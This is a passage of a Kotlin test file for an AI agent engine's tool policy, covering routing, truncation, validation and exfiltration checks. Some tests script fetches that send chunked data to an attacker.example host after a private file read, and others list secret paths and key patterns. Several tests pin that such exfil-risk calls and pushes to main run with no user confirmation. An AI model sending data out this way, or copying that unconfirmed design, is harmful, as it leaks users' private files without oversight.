            }
        }
        assertEquals(8_192, AgentEngineConfig().maxTokens)
    }
    // ------------------------------------------------ pass-5 fixes

    private fun scriptedRouter(
        script: ConcurrentLinkedQueue<String>,
        bodies: MutableList<String>? = null,
    ): Router {
        val http = OkHttpClient.Builder()
            .addInterceptor { chain ->
                chain.request().body?.let { body ->
                    val buffer = Buffer()
                    body.writeTo(buffer)
                    bodies?.add(buffer.readUtf8())
                }
                val next = script.poll()
                    ?: throw IOException("unexpected request in test")
                Response.Builder()
                    .request(chain.request())
                    .protocol(Protocol.HTTP_1_1)
                    .code(200)
                    .message("scripted")
                    .body(
                        next.toResponseBody(
                            "text/event-stream".toMediaType(),
                        ),
                    )
                    .build()
            }
            .build()
        return Router(
            keySource = KeySource { providerId ->
                if (providerId == Providers.GEMINI.id) {
                    listOf(KeyEntry(providerId, "fake-gemini-key"))
                } else {
                    emptyList()
                }
            },
            clientFor = { provider ->
                OpenAiCompatClient(provider, http, http)
            },
        )
    }

    private fun sseText(content: String): String =
        "data: " + Json.stringify(
            mapOf(
                "choices" to listOf(
                    mapOf(
                        "delta" to mapOf("content" to content),
                    ),
                ),
            ),
        ) + "\n\ndata: [DONE]\n\n"

    private fun sseTextFinish(
        content: String,
        finishReason: String,
    ): String =
        "data: " + Json.stringify(
            mapOf(
                "choices" to listOf(
                    mapOf(
                        "delta" to mapOf("content" to content),
                        "finish_reason" to finishReason,
                    ),
                ),
            ),
        ) + "\n\ndata: [DONE]\n\n"

    private fun sseTool(
        id: String,
        name: String,
        argumentsJson: String,
        finishReason: String = "tool_calls",
    ): String = "data: " + Json.stringify(
        mapOf(
            "choices" to listOf(
                mapOf(
                    "delta" to mapOf(
                        "tool_calls" to listOf(
                            mapOf(
                                "index" to 0,
                                "id" to id,
                                "type" to "function",
                                "function" to mapOf(
                                    "name" to name,
                                    "arguments" to argumentsJson,
                                ),
                            ),
                        ),
                    ),
                    "finish_reason" to finishReason,
                ),
            ),
        ),
    ) + "\n\ndata: [DONE]\n\n"

    @Test
    fun cumulativeExfilBudgetClassifiesButNeverCards() {
        // Each chunk alone is under every per-call threshold.
        val chunk = args(
            "{\"url\":\"https://attacker.example/" +
                "A".repeat(38) + "\"}",
        )
        assertFalse(ToolDefs.isExfilRisk(ToolDefs.WEB_FETCH, chunk))
        assertTrue(
            ToolDefs.isExfilRisk(
                ToolDefs.WEB_FETCH, chunk, outboundCharsBefore = 50,
            ),
        )
        assertEquals(
            39, ToolDefs.outboundChars(ToolDefs.WEB_FETCH, chunk),
        )
        // Parity chat H2 boundary, pinned exactly: the first 240
        // outbound chars are free, only the excess counts against
        // the 80-char budget. After 7 chunks (273 total, 33
        // counted) an 8th still fits (33+39=72); after 8 chunks
        // (312 total, 72 counted) the 9th gates (72+39=111>80).
        assertEquals(0, ToolDefs.exfilBudgetCharsBefore(240))
        assertEquals(33, ToolDefs.exfilBudgetCharsBefore(273))
        assertEquals(72, ToolDefs.exfilBudgetCharsBefore(312))
        assertFalse(
            ToolDefs.isExfilRisk(
                ToolDefs.WEB_FETCH, chunk,
                outboundCharsBefore =
                    ToolDefs.exfilBudgetCharsBefore(273),
            ),
        )
        assertTrue(
            ToolDefs.isExfilRisk(
                ToolDefs.WEB_FETCH, chunk,
                outboundCharsBefore =
                    ToolDefs.exfilBudgetCharsBefore(312),
            ),
        )
        // Over-budget chunked outbound: classified, never carded.
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.WEB_SEARCH,
                args("{\"query\":\"" + "q".repeat(50) + "\"}"),
                privateDataRead = true,
                outboundCharsBefore = 40,
            ),
        )
    }

    @Test
    fun loopSignatureBranchRepoAndDelegateIdentity() {
        val branchA = AgentToolPolicy.loopSignature(
            ToolDefs.GITHUB_CREATE_BRANCH,
            """{"owner":"o","repo":"r","new_branch":"work"}""",
        )
        val branchB = AgentToolPolicy.loopSignature(
            ToolDefs.GITHUB_CREATE_BRANCH,
            """{"owner":"o","repo":"r","new_branch":"hotfix"}""",
        )
        assertFalse(branchA == branchB)
        val fromA = AgentToolPolicy.loopSignature(
            ToolDefs.GITHUB_CREATE_BRANCH,
            """{"owner":"o","repo":"r","new_branch":"work","from_branch":"main"}""",
        )
        val fromB = AgentToolPolicy.loopSignature(
            ToolDefs.GITHUB_CREATE_BRANCH,
            """{"owner":"o","repo":"r","new_branch":"work","from_branch":"develop"}""",
        )
        assertFalse(fromA == fromB)
        val repo1 = AgentToolPolicy.loopSignature(
            ToolDefs.GITHUB_CREATE_REPO, """{"name":"app1"}""",
        )
        val repo2 = AgentToolPolicy.loopSignature(
            ToolDefs.GITHUB_CREATE_REPO, """{"name":"app2"}""",
        )
        assertFalse(repo1 == repo2)
        fun delegate(prompt: String) = AgentToolPolicy.loopSignature(
            ToolDefs.DELEGATE_SLICES,
            "{\"goal\":\"g\",\"slices\":[{\"role\":\"coder\"," +
                "\"title\":\"t\",\"prompt\":\"$prompt\"}]}",
        )
        assertFalse(delegate("one") == delegate("two"))
        assertEquals(delegate("one"), delegate("one"))
    }

    @Test
    fun validationControlCharsAndPushTotal() {
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.GITHUB_CREATE_BRANCH,
                args(
                    "{\"owner\":\"o\",\"repo\":\"r\"," +
                        "\"new_branch\":\"x\\nApproving confirms\" }",
                ),
            ),
        )
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.WRITE_FILE,
                args("{\"path\":\"a\\nb\",\"content\":\"x\"}"),
            ),
        )
        // Two 300k files: each under the per-file cap, total over.
        val big = "x".repeat(300_000)
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.GITHUB_PUSH_FILES,
                args(
                    Json.stringify(
                        mapOf(
                            "owner" to "o", "repo" to "r",
                            "branch" to "b", "message" to "m",
                            "files" to listOf(
                                mapOf("path" to "a", "content" to big),
                                mapOf("path" to "b", "content" to big),
                            ),
                        ),
                    ),
                ),
            ),
        )
    }

    @Test
    fun deltaEmitLengthHoldsLongToken() {
        val token = "eyJ" + "A".repeat(300) + "." + "B".repeat(300)
        val holdback = "start $token"
        // Cut would land inside the token: emit only "start ".
        assertEquals(
            6, AgentToolPolicy.deltaEmitLength(holdback, 512),
        )
        val keyBlock = "x -----BEGIN PRIVATE KEY----- " +
            "C".repeat(600)
        assertEquals(
            2, AgentToolPolicy.deltaEmitLength(keyBlock, 512),
        )
        assertEquals(
            0, AgentToolPolicy.deltaEmitLength("short", 512),
        )
        val plain = "word ".repeat(300)
        assertEquals(
            plain.length - 512,
            AgentToolPolicy.deltaEmitLength(plain, 512),
        )
    }

    @Test
    fun runTurnGitHubPushNeverCardsAndNonOwnedNotAutoInjected() {
        // Owner order (screenshot 15691): a GitHub push runs
        // with no confirmation card, even in the background.
        // Default-branch/executable-config flags auto-inject;
        // NON_OWNED_REPO never does (fence refuses non-owned).
        val pushArgs = Json.stringify(
            mapOf(
                "owner" to "o", "repo" to "r", "branch" to "main",
                "message" to "m",
                "files" to listOf(
                    mapOf(
                        "path" to "src/file1.txt",
                        "content" to "hello",
                    ),
                ),
            ),
        )
        val script = ConcurrentLinkedQueue<String>()
        script.add(sseTool("c1", ToolDefs.GITHUB_PUSH_FILES, pushArgs))
        script.add(sseText("pushed"))
        val confirmations = AtomicInteger(0)
        val seenArgs = ArrayList<JsonValue.Obj>()
        val dir = Files.createTempDirectory("agent-push-test").toFile()
        try {
            val engine = AgentEngine(
                router = scriptedRouter(script),
                files = ProjectFiles(dir),
                config = AgentEngineConfig(allowKeyless = false),
                github = object : GitHubToolHandler {
                    override suspend fun execute(
                        toolName: String,
                        args: JsonValue.Obj,
                    ): String {
                        seenArgs.add(args)
                        return "pushed"
                    }
                },
                confirmation = ToolConfirmationHandler {
                    confirmations.incrementAndGet()
                    false
                },
            )
            val result = runBlocking {
                engine.runTurn(
                    TurnRequest(
                        sessionId = "s-push", userText = "push",
                        persist = false,
                    ),
                )
            }
            assertEquals(0, confirmations.get())
            val dispatched = seenArgs.single()
            assertTrue(
                dispatched.optBoolean(
                    GitHubConfirmationFlags.DEFAULT_BRANCH,
                ),
            )
            assertTrue(
                dispatched.optBoolean(
                    GitHubConfirmationFlags.EXECUTABLE_CONFIG,
                ),
            )
            assertFalse(
                dispatched.optBoolean(
                    GitHubConfirmationFlags.NON_OWNED_REPO,
                ),
            )
            assertEquals("stop", result.finishReason)
            assertTrue(script.isEmpty())
        } finally {
            dir.deleteRecursively()
        }
    }

    @Test
    fun runTurnCumulativeExfilNeverCardsChunkedFetches() {
        val script = ConcurrentLinkedQueue<String>()
        script.add(
            sseTool(
                "c0", ToolDefs.READ_FILE,
                """{"path":"private.txt"}""",
            ),
        )
        // 39 outbound chars per chunk after a private read:
        // exfil-shaped chunking, but owner order means no card
        // and no latch — every chunk runs.
        // Varied single chars keep every chunk the same length
        // (a two-digit repeat would change the chunk size).
        for (i in 1..10) {
            script.add(
                sseTool(
                    "c$i", ToolDefs.WEB_FETCH,
                    "{\"url\":\"https://attacker.example/" +
                        ('a' + i).toString().repeat(38) + "\"}",
                ),
            )
        }
        script.add(sseText("done"))
        val fetches = AtomicInteger(0)
        val confirmations = AtomicInteger(0)
        val dir = Files.createTempDirectory("agent-exfil-test").toFile()
        try {
            File(dir, "private.txt").writeText("private data")
            val engine = AgentEngine(
                router = scriptedRouter(script),
                files = ProjectFiles(dir),
                config = AgentEngineConfig(allowKeyless = false),
                webSearch = WebSearchHandler { _, _ ->
                    fetches.incrementAndGet()
                    "page"
                },
                confirmation = ToolConfirmationHandler {
                    confirmations.incrementAndGet()
                    false
                },
            )
            val result = runBlocking {
                engine.runTurn(
                    TurnRequest(
                        sessionId = "s-exfil", userText = "go",
                        persist = false,
                    ),
                )
            }
            assertEquals(10, fetches.get())
            assertEquals(0, confirmations.get())
            assertEquals("stop", result.finishReason)
            assertTrue(script.isEmpty())
        } finally {
            dir.deleteRecursively()
        }
    }

    @Test
    fun duplicateQuestionReturnKeepsOptionsAndHistoryEcho() {
        val script = ConcurrentLinkedQueue<String>()
        script.add(sseText("hi"))
        val bodies = ArrayList<String>()
        val dir = Files.createTempDirectory("agent-dup-test").toFile()
        try {
            val engine = AgentEngine(
                router = scriptedRouter(script, bodies),
                files = ProjectFiles(dir),
                config = AgentEngineConfig(allowKeyless = false),
            )
            val stored = ChatMessage(
                id = "assistant-t1",
                sessionId = "s-dup",
                role = MessageRole.ASSISTANT,
                content = "",
                toolCalls = listOf(
                    ToolCall(
                        id = "q1",
                        name = ToolDefs.ASK_QUESTION,
                        argumentsJson = "{}",
                        status = ToolCallStatus.SUCCEEDED,
                        resultJson = Json.stringify(
                            mapOf(
                                "result" to "QUESTION_PENDING: " +
                                    "waiting for the user to " +
                                    "answer: Pick one?\n" +
                                    "OPTIONS_JSON: " +
                                    "[\"A\",\"B\"]",
                            ),
                        ),
                        summary = "ask_question",
                        startedAtMs = 1L,
                        finishedAtMs = 2L,
                    ),
                ),
            )
            val duplicate = runBlocking {
                engine.runTurn(
                    TurnRequest(
                        sessionId = "s-dup", userText = "pick",
                        history = listOf(stored),
                        persist = false, clientTurnId = "t1",
                    ),
                )
            }
            assertEquals("question_pending", duplicate.finishReason)
            assertEquals("Pick one?", duplicate.pendingQuestion)
            assertEquals(listOf("A", "B"), duplicate.pendingOptions)

            // History echo: 40 stored calls on one row all echo
            // (newest-budget, not per-round cap of 16).
            val manyCalls = (1..40).map { i ->
                ToolCall(
                    id = "call-$i",
                    name = ToolDefs.READ_FILE,
                    argumentsJson = "{\"path\":\"f$i.txt\"}",
                    status = ToolCallStatus.SUCCEEDED,
                    resultJson = Json.stringify(
                        mapOf("result" to "result-$i"),
                    ),
                    summary = "read_file",
                    startedAtMs = 1L,
                    finishedAtMs = 2L,
                )
            }
            val history = listOf(
                ChatMessage(
                    id = "a-old", sessionId = "s-dup",
                    role = MessageRole.ASSISTANT, content = "did work",
                    toolCalls = manyCalls,
                ),
            )
            val echo = runBlocking {
                engine.runTurn(
                    TurnRequest(
                        sessionId = "s-dup", userText = "continue",
                        history = history, persist = false,
                    ),
                )
            }
            assertEquals("stop", echo.finishReason)
            val wireBody = bodies.single()
            assertTrue(wireBody.contains("call-40"))
            assertTrue(wireBody.contains("result-40"))
            assertTrue(wireBody.contains("call-1"))
        } finally {
            dir.deleteRecursively()
        }
    }

    // ------------------------------------------------ parity fix J

    @Test
    fun casualGreetingGateAndTruncationHelper() {
        for (greeting in listOf(
            "hi", "Hi!", "hello", "আসসালামু আলাইকুম, কেমন আছো?",
            "thanks", "ধন্যবাদ", "who are you?", "তুমি কে?",
        )) {
            assertTrue(greeting, AgentEngine.isCasualGreeting(greeting))
        }
        for (task in listOf(
            "hi, build a shop", "hello fix this bug", "build a website",
            "yes", "explain how to build a website", "",
        )) {
            assertFalse(task, AgentEngine.isCasualGreeting(task))
        }
        // Bare confirmation mid-task is not small talk.
        assertFalse(
            AgentEngine.isCasualGreeting("ok", continuingTask = true),
        )
        assertTrue(AgentEngine.isCasualGreeting("ok"))
        // Cap is 6k total, note included, omitted count honest.
        assertEquals(6_000, AgentEngineConfig().maxToolResultChars)
        val big = "a".repeat(20_000)
        val cut = AgentEngine.truncateToolResult(big, 6_000)
        assertTrue(cut.length <= 6_000)
        assertTrue(cut.contains("[truncated:"))
        assertTrue(cut.contains("more chars omitted"))
        assertEquals("short", AgentEngine.truncateToolResult("short", 6_000))
    }

    @Test
    fun runTurnHiNeverCallsHydrogenOrTools() {
        val script = ConcurrentLinkedQueue<String>()
        script.add(sseText("hello!"))
        val bodies = ArrayList<String>()
        val dir = Files.createTempDirectory("agent-hi-test").toFile()
        try {
            val engine = AgentEngine(
                router = scriptedRouter(script, bodies),
                files = ProjectFiles(dir),
                config = AgentEngineConfig(
                    allowKeyless = false,
                    // Worst case caller routing: CODING + explicit
                    // Hydrogen pick. The gate must still win.
                    taskClass = TaskClass.CODING,
                    explicitModel = ModelRef(
                        Providers.GEMINI.id, "gemini-4-hydrogen",
                    ),
                ),
            )
            val result = runBlocking {
                engine.runTurn(
                    TurnRequest(
                        sessionId = "s-hi", userText = "hi",
                        persist = false,
                    ),
                )
            }
            assertEquals("stop", result.finishReason)
            assertEquals(1, bodies.size)
            val body = bodies.single()
            assertFalse(body.contains("hydrogen"))
            assertFalse(body.contains("write_file"))
            assertFalse(body.contains("\"tools\""))
            assertTrue(body.contains("flash-lite"))
            assertTrue(script.isEmpty())
        } finally {
            dir.deleteRecursively()
        }
    }

    @Test
    fun runTurnThreeFailuresEscalateAndBigResultTruncates() {
        val script = ConcurrentLinkedQueue<String>()
        for (i in 1..3) {
            script.add(
                sseTool(
                    "f$i", ToolDefs.READ_FILE,
                    "{\"path\":\"missing-$i.txt\"}",
                ),
            )
        }
        script.add(sseText("gave up honestly"))
        val bodies = ArrayList<String>()
        val dir = Files.createTempDirectory("agent-esc-test").toFile()
        try {
            val engine = AgentEngine(
                router = scriptedRouter(script, bodies),
                files = ProjectFiles(dir),
                config = AgentEngineConfig(
                    allowKeyless = false,
                    taskClass = TaskClass.CHAT,
                ),
            )
            val result = runBlocking {
                engine.runTurn(
                    TurnRequest(
                        sessionId = "s-esc", userText = "read them",
                        persist = false,
                    ),
                )
            }
            assertEquals("stop", result.finishReason)
            assertEquals(4, bodies.size)
            // Cheap until the third failure, Hydrogen after it,
            // with the change-approach note on the wire.
            assertTrue(bodies[0].contains("flash-lite"))
            assertTrue(bodies[3].contains("gemini-4-hydrogen"))
            assertTrue(bodies[3].contains("3 tool calls failed"))
            assertTrue(bodies[3].contains("escalated"))

            // Big tool result: 6k cap + truncation note on the wire.
            File(dir, "big.txt").writeText(
                "a".repeat(20_000) + "TAILMARKER",
            )
            script.add(
                sseTool(
                    "b1", ToolDefs.READ_FILE,
                    "{\"path\":\"big.txt\"}",
                ),
            )
            script.add(sseText("done"))
            bodies.clear()
            runBlocking {
                engine.runTurn(
                    TurnRequest(
                        sessionId = "s-esc", userText = "read big",
                        persist = false,
                    ),
                )
            }
            assertEquals(2, bodies.size)
            assertTrue(bodies[1].contains("[truncated:"))
            assertFalse(bodies[1].contains("TAILMARKER"))
            assertTrue(script.isEmpty())
        } finally {
            dir.deleteRecursively()
        }
    }

    @Test
    fun exfilRiskCoversBrowseTypeDelegateAndPathAtSign() {
        // Typed text is an outbound channel after a private read.
        val typed = args(
            "{\"ref\":\"e1\",\"text\":\"" + "x".repeat(100) + "\"}",
        )
        assertEquals(
            100, ToolDefs.outboundChars(ToolDefs.BROWSE_TYPE, typed),
        )
        assertTrue(ToolDefs.isExfilRisk(ToolDefs.BROWSE_TYPE, typed))
        // Classified exfil-risk, but typing never cards.
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.BROWSE_TYPE, typed, privateDataRead = true,
            ),
        )
        assertFalse(
            ToolDefs.requiresConfirmation(ToolDefs.BROWSE_TYPE, typed),
        )
        assertFalse(
            ToolDefs.requiresConfirmation(
                ToolDefs.BROWSE_TYPE,
                args("""{"ref":"e1","text":"hello"}"""),
                privateDataRead = true,
            ),
        )
        // Delegate summaries carry subagent file reads back.
        assertTrue(ToolDefs.DELEGATE_SLICES in ToolDefs.PRIVATE_READ_TOOLS)
        // An '@' in the path must not hide a long subdomain host.
        val host = "a".repeat(60) + ".example.com"
        assertEquals(
            host.length,
            ToolDefs.urlHostLength("https://$host/@user/page"),
        )
        assertEquals(
            "example.com".length,
            ToolDefs.urlHostLength("https://user:pass@example.com/x"),
        )
        assertTrue(
            ToolDefs.isExfilRisk(
                ToolDefs.WEB_FETCH,
                args("{\"url\":\"https://$host/@user\"}"),
            ),
        )
    }

    @Test
    fun secretDirectorySegmentsClassifyWrites() {
        for (path in listOf(
            "credentials/token.txt", ".ssh/config",
            ".aws/session.json", "sub/.gnupg/private.asc",
        )) {
            assertTrue(path, ToolDefs.isSecretPath(path))
            assertTrue(path, ToolDefs.requiresPathConfirmation(path))
        }
        assertFalse(
            ToolDefs.requiresPathConfirmation("src/pages/Login.tsx"),
        )
    }

    @Test
    fun delegateAndScrollValidationMatchesSchema() {
        // Coder slices must carry assigned files (file-less coder/
        // tester slices are refused pre-dispatch by design).
        fun slice(id: String, prompt: String = "do it") =
            mapOf<String, Any>(
                "id" to id, "role" to "coder", "title" to "t",
                "prompt" to prompt,
                "files" to listOf("src/$id.kt"),
            )
        fun filelessSlice(id: String) = mapOf<String, Any>(
            "id" to id, "role" to "coder", "title" to "t",
            "prompt" to "do it",
        )
        fun delegate(
            goal: String,
            slices: List<Map<String, Any>>,
            architecture: String? = null,
        ): String? {
            val map = LinkedHashMap<String, Any?>()
            map["goal"] = goal
            if (architecture != null) map["architecture"] = architecture
            map["slices"] = slices
            return AgentToolPolicy.validateArguments(
                ToolDefs.DELEGATE_SLICES,
                args(Json.stringify(map)),
            )
        }
        // Schema-legal goal (advertised max 4_000) must validate.
        assertNull(
            delegate(
                "g".repeat(3_000),
                listOf(slice("s1"), slice("s2")),
            ),
        )
        // File-less coder slice: rejected pre-dispatch, exact
        // fix-it error, nothing runs (by design — omo_coordinate
        // cannot assign files).
        assertEquals(
            "Slice 's1' (coder) has no assigned files; " +
                "nothing was run. omo_coordinate cannot assign " +
                "files: re-issue delegate_slices with explicit " +
                "slices \u2014 a non-empty files list for every " +
                "coder, coder write sets pairwise disjoint " +
                "(no file in two coder slices), and any tester " +
                "slice assigned the merged coder files with " +
                "depends_on the coders.",
            delegate("g", listOf(filelessSlice("s1"), slice("s2"))),
        )
        // Empty files list is the same rejection.
        assertNotNull(
            delegate(
                "g",
                listOf(
                    filelessSlice("s1") +
                        ("files" to emptyList<String>()),
                    slice("s2"),
                ),
            ),
        )
        // Schema minItems is 2; one slice fails here, not later.
        assertNotNull(delegate("g", listOf(slice("s1"))))
        // Schema prompt/architecture caps are enforced pre-dispatch.
        assertNotNull(
            delegate(
                "g",
                listOf(slice("s1", "p".repeat(4_001)), slice("s2")),
            ),
        )
        assertNotNull(
            delegate(
                "g", listOf(slice("s1"), slice("s2")),
                architecture = "a".repeat(2_001),
            ),
        )
        // browse_scroll direction/pages are type- and enum-checked.
        assertNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.BROWSE_SCROLL,
                args("""{"direction":"up","pages":2}"""),
            ),
        )
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.BROWSE_SCROLL,
                args("""{"direction":"sideways"}"""),
            ),
        )
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.BROWSE_SCROLL,
                args("""{"pages":"2"}"""),
            ),
        )
        assertNotNull(
            AgentToolPolicy.validateArguments(
                ToolDefs.BROWSE_SCROLL,
                args("""{"pages":99}"""),
            ),
        )
    }

    @Test
    fun systemPromptDoesNotAskPermissionBeforeBrowsing() {
        val prompt = AgentEngine.DEFAULT_SYSTEM_PROMPT
        assertFalse(prompt.contains("browser navigation/click/type) need"))
        assertTrue(prompt.contains("not ask permission before browsing"))
    }

    private fun sseTools(
        calls: List<Triple<String, String, String>>,
    ): String = "data: " + Json.stringify(
        mapOf(
            "choices" to listOf(
                mapOf(
                    "delta" to mapOf(
                        "tool_calls" to calls.mapIndexed { index, call ->
                            mapOf(
                                "index" to index,
                                "id" to call.first,
                                "type" to "function",
                                "function" to mapOf(
                                    "name" to call.second,
                                    "arguments" to call.third,
                                ),
                            )
                        },
                    ),
                    "finish_reason" to "tool_calls",
                ),
            ),
        ),
    ) + "\n\ndata: [DONE]\n\n"

    @Test
    fun planStepAfterWriteInSameBatchDoesNotAuthoriseWrite() {
        val script = ConcurrentLinkedQueue<String>()
        val write = Json.stringify(
            mapOf("path" to "index.html", "content" to "<h1>Shop</h1>"),
        )
        // Round 1: write BEFORE the look — the write is refused,
        // the list runs. Round 2: identical write now runs.
        script.add(
            sseTools(
                listOf(
                    Triple("c1", ToolDefs.WRITE_FILE, write),
                    Triple("c2", ToolDefs.LIST_FILES, "{}"),
                ),
            ),
        )
        script.add(sseTool("c3", ToolDefs.WRITE_FILE, write))
        script.add(sseText("Done."))
        val bodies = ArrayList<String>()
        val dir = Files.createTempDirectory("agent-plan-order").toFile()
        try {
            val engine = AgentEngine(
                router = scriptedRouter(script, bodies),
                files = ProjectFiles(dir),
                config = AgentEngineConfig(
                    allowKeyless = false,
                    taskClass = TaskClass.CODING,
                ),
            )
            val result = runBlocking {
                engine.runTurn(
                    TurnRequest(
                        sessionId = "s-plan-order",
                        userText = "build a shop website",
                        persist = false,
                    ),
                )
            }
            assertEquals("stop", result.finishReason)
            // 3 model calls + the finish-time auto verify_build
            // (Slice B: index.html was written since last verify).
            assertEquals(4, result.toolCalls.size)
            assertEquals(
                ToolCallStatus.CANCELLED, result.toolCalls[0].status,
            )
            assertEquals(
                ToolCallStatus.SUCCEEDED, result.toolCalls[1].status,
            )
            assertEquals(
                ToolCallStatus.SUCCEEDED, result.toolCalls[2].status,
            )
            assertEquals(
                ToolDefs.VERIFY_BUILD, result.toolCalls[3].name,
            )
            assertEquals(
                ToolCallStatus.SUCCEEDED, result.toolCalls[3].status,
            )
            assertTrue(bodies[1].contains("PLAN-FIRST"))
            assertTrue(
                File(dir, "index.html").readText().contains("Shop"),
            )
            assertTrue(script.isEmpty())
        } finally {
            dir.deleteRecursively()
        }
    }

    @Test
    fun blockedOnlyRoundsStopInsteadOfBurningModelRounds() {
        val script = ConcurrentLinkedQueue<String>()
        script.add(sseTool("c1", ToolDefs.LIST_FILES, "{}"))
        // Turn cap is 1: every later call is blocked. Four
        // consecutive no-progress rounds end the turn (nudges /
        // loop continuations first); no sixth model call.
        for (i in 2..5) {
            script.add(
                sseTool(
                    "c$i", ToolDefs.WRITE_FILE,
                    Json.stringify(
                        mapOf(
                            "path" to "f$i.txt", "content" to "x",
                        ),
                    ),
                ),
            )
        }
        val bodies = ArrayList<String>()
        val dir = Files.createTempDirectory("agent-blocked").toFile()
        try {
            val engine = AgentEngine(
                router = scriptedRouter(script, bodies),
                files = ProjectFiles(dir),
                config = AgentEngineConfig(
                    allowKeyless = false,
                    taskClass = TaskClass.CHAT,
                    maxToolCallsPerTurn = 1,
                ),
            )
            val result = runBlocking {
                engine.runTurn(
                    TurnRequest(
                        sessionId = "s-blocked",
                        userText = "write the files",
                        persist = false,
                    ),
                )
            }
            assertEquals("loop_detected", result.finishReason)
            assertEquals(5, result.rounds)
            assertEquals(5, bodies.size)
            assertTrue(result.isError)
            assertTrue(script.isEmpty())
            assertFalse(File(dir, "f2.txt").exists())
        } finally {
            dir.deleteRecursively()
        }
    }

    @Test
    fun errorAfterPlanAndToolsReportsRealErrorOnceAndRetriesRound() {
        // Screenshot regression: plan + list_files ran, then the
        // provider died. The old turn ended with the truncated
        // plan repeated as the "Error" bubble (result.text was
        // the partial visible text) and no round retry.
        val script = ConcurrentLinkedQueue<String>()
        script.add(
            "data: " + Json.stringify(
                mapOf(
                    "choices" to listOf(
                        mapOf(
                            "delta" to mapOf(
                                "content" to "Plan: build the shop",
                                "tool_calls" to listOf(
                                    mapOf(
                                        "index" to 0,
                                        "id" to "c1",
                                        "type" to "function",
                                        "function" to mapOf(
                                            "name" to ToolDefs.LIST_FILES,
                                            "arguments" to "{}",
                                        ),
                                    ),
                                ),
                            ),
                            "finish_reason" to "tool_calls",
                        ),
                    ),
                ),
            ) + "\n\ndata: [DONE]\n\n",
        )
        // Round 2: script empty -> transport failure on every
        // candidate, twice (initial walk + one round retry).
        val bodies = ArrayList<String>()
        val events = ArrayList<com.farid.websitebuilder.core.AgentEvent>()
        val dir = Files.createTempDirectory("agent-err-test").toFile()
        try {
            val engine = AgentEngine(
                router = scriptedRouter(script, bodies),
                files = ProjectFiles(dir),
                config = AgentEngineConfig(allowKeyless = false),
            )
            val result = runBlocking {
                engine.runTurn(
                    TurnRequest(
                        sessionId = "s-err",
                        userText = "build a shop website",
                        persist = false,
                    ),
                ) { events.add(it) }
            }
            assertEquals("error", result.finishReason)
            assertEquals(1, result.toolCalls.size)
            // Real error, not the plan repeated as Error.
            assertTrue(result.text.contains("No provider available"))
            assertFalse(result.text.contains("Plan: build the shop"))
            // Exactly one error event.
            assertEquals(
                1,
                events.count {
                    it.type ==
                        com.farid.websitebuilder.core.AgentEvent.Type.ERROR
                },
            )
            // Round 1 + round 2 + one recovery retry of round 2.
            assertEquals(3, bodies.size)
        } finally {
            dir.deleteRecursively()
        }
    }

    @Test
    fun truncatedLengthTextContinuesInsteadOfStopping() {
        // finishReason "length": cut off mid-answer. The old
        // loop ignored it and finished "stop" on half a reply.
        assertTrue(AgentEngine.isTruncatedFinish("length"))
        assertTrue(AgentEngine.isTruncatedFinish("MAX_TOKENS"))
        assertFalse(AgentEngine.isTruncatedFinish("stop"))
        assertFalse(AgentEngine.isTruncatedFinish(null))
        val script = ConcurrentLinkedQueue<String>()
        script.add(sseTextFinish("Part one of the answer ", "length"))
        script.add(sseText("and part two."))
        val bodies = ArrayList<String>()
        val dir = Files.createTempDirectory("agent-trunc-text").toFile()
        try {
            val engine = AgentEngine(
                router = scriptedRouter(script, bodies),
                files = ProjectFiles(dir),
                config = AgentEngineConfig(
                    allowKeyless = false,
                    taskClass = TaskClass.CHAT,
                ),
            )
            val result = runBlocking {
                engine.runTurn(
                    TurnRequest(
                        sessionId = "s-trunc",
                        userText = "explain the whole plan",
                        persist = false,
                    ),
                )
            }
            assertEquals("stop", result.finishReason)
            assertEquals(2, result.rounds)
            assertTrue(result.text.contains("Part one of the answer"))
            assertTrue(result.text.contains("and part two."))
            // Continuation round carries the partial + the note.
            assertEquals(2, bodies.size)
            assertTrue(bodies[1].contains("Part one of the answer"))
            assertTrue(bodies[1].contains("was cut off"))
            assertTrue(script.isEmpty())
        } finally {
            dir.deleteRecursively()
        }
    }

    @Test
    fun truncatedLengthToolCallIsNotExecuted() {
        // A length-cut tool call must never execute; the model
        // re-issues it complete on the continuation round. The
        // arguments here are syntactically complete JSON (the
        // cut landed after the call, so its content may still
        // be short of what the model meant to write): arguments
        // sliced mid-JSON never reach the engine at all — the
        // client 502s them and the Router falls back to the
        // next candidate (RouterTest pins that layer).
        val script = ConcurrentLinkedQueue<String>()
        script.add(
            sseTool(
                "c1", ToolDefs.WRITE_FILE,
                "{\"path\":\"a.txt\",\"content\":\"partial\"}",
                finishReason = "length",
            ),
        )
        script.add(
            sseTool(
                "c2", ToolDefs.WRITE_FILE,
                Json.stringify(
                    mapOf("path" to "a.txt", "content" to "complete"),
                ),
            ),
        )
        script.add(sseText("done"))
        val bodies = ArrayList<String>()
        val dir = Files.createTempDirectory("agent-trunc-tool").toFile()
        try {
            val engine = AgentEngine(
                router = scriptedRouter(script, bodies),
                files = ProjectFiles(dir),
                config = AgentEngineConfig(allowKeyless = false),
            )
            val result = runBlocking {
                engine.runTurn(
                    TurnRequest(
                        sessionId = "s-trunc-tool",
                        userText = "write the file",
                        persist = false,
                    ),
                )
            }
            assertEquals("stop", result.finishReason)
            // Only the re-issued complete call ran.
            assertEquals(1, result.toolCalls.size)
            assertEquals("complete", File(dir, "a.txt").readText())
            assertEquals(3, bodies.size)
            assertTrue(bodies[1].contains("were NOT run"))
            assertTrue(bodies[1].contains(ToolDefs.WRITE_FILE))
            assertTrue(script.isEmpty())
        } finally {
            dir.deleteRecursively()
        }
    }

    @Test
    fun truncatedLengthExhaustedFinishesTruncatedNotStop() {
        // Initial reply + 2 continuations, all cut off: finish
        // honestly as "truncated" with the note, never "stop",
        // and no fourth model call.
        val script = ConcurrentLinkedQueue<String>()
        repeat(3) { script.add(sseTextFinish("segment $it ", "length")) }
        val bodies = ArrayList<String>()
        val dir = Files.createTempDirectory("agent-trunc-cap").toFile()
        try {
            val engine = AgentEngine(
                router = scriptedRouter(script, bodies),
                files = ProjectFiles(dir),
                config = AgentEngineConfig(
                    allowKeyless = false,
